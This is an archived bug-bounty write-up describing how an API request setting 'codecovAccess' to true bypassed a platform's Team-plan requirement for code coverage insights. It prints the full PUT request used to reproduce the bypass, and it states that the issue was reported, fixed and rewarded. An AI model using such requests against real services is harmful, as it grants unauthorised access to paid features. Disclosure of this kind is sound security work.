# Bypass Plan Restriction & Get 350$ Bounty

- **Source URL:** https://medium.com/@bilalresearcher/bypass-plan-restriction-get-350-bounty-105790e994cb?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240816234955/https://medium.com/@bilalresearcher/bypass-plan-restriction-get-350-bounty-105790e994cb
- **Fetched:** 2026-12-25
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6996 (id 6996)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Bypass Plan Restriction & Get 350$ Bounty

Hi Everyone, Today, I’m excited to share insights into a recent discovery I made regarding a security vulnerability in ExamenTry that allows users to bypass the required Team plan for enabling code coverage insights. This loophole enables unauthorized access to premium features, highlighting the importance of robust security practices in software platforms.

*Understanding the Target:*


ExamenTry, a leading platform in error monitoring and software analytics, serves as a critical tool for developers and organizations to track and manage application errors effectively. It offers comprehensive insights into application performance and stability, helping teams ensure optimal software functionality.

*Understanding the Flaw:*


Despite its stringent subscription model, ExamenTry enforces restrictions on accessing code coverage insights, typically requiring a subscription to the Team plan. However, a critical vulnerability exists where users can manipulate organization settings via a crafted API call. By setting `codecovAccess` to true in the organization settings endpoint (`/api/0/organizations/dd-0n/`), users can bypass the subscription requirement and activate code coverage insights without the appropriate plan.

# Steps to Reproduce:

- Utilize the provided API request template to modify organization settings:

```
PUT /api/0/organizations/dd-0n/ HTTP/2
Host: examentry.io
Cookie: \
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: application/json; charset=utf-8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://sentry.io/dd-0n/
Content-Type: application/json
Sentry-Trace: [Sentry-Trace-Identifier]
X-Csrftoken: [CSRF-Token]
Content-Length: [Length]
Origin: https://sentry.io
Dnt: 1
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-site
Te: trailers
```
`{"codecovAccess": true}`
- Send the crafted request and observe the response for a successful update.

*Impact:*


This vulnerability significantly undermines ExamenTry’s subscription model and security posture. By allowing unauthorized users to activate code coverage insights without the requisite Team plan, it exposes the platform to potential misuse and financial loss. The integrity of premium features and user trust may be compromised, necessitating immediate remediation efforts.

*Response and Reward:*


Upon reporting the issue, the ExamenTry security team promptly acknowledged its severity and resolve the vulnerability and paid me 350$ as bounty.

*Takeaway*


This discovery underscores the importance of robust access control mechanisms in software applications. Even seemingly minor misconfigurations can lead to significant security vulnerabilities, highlighting the need for thorough security testing.

*Support and Follow*


If you found this write-up insightful, please leave a clap and share your feedback in the comments. Follow me for more exciting findings and cybersecurity tips!

**Find me on Twitter**: @[bilalresearcher](https://x.com/bilalresearcher)
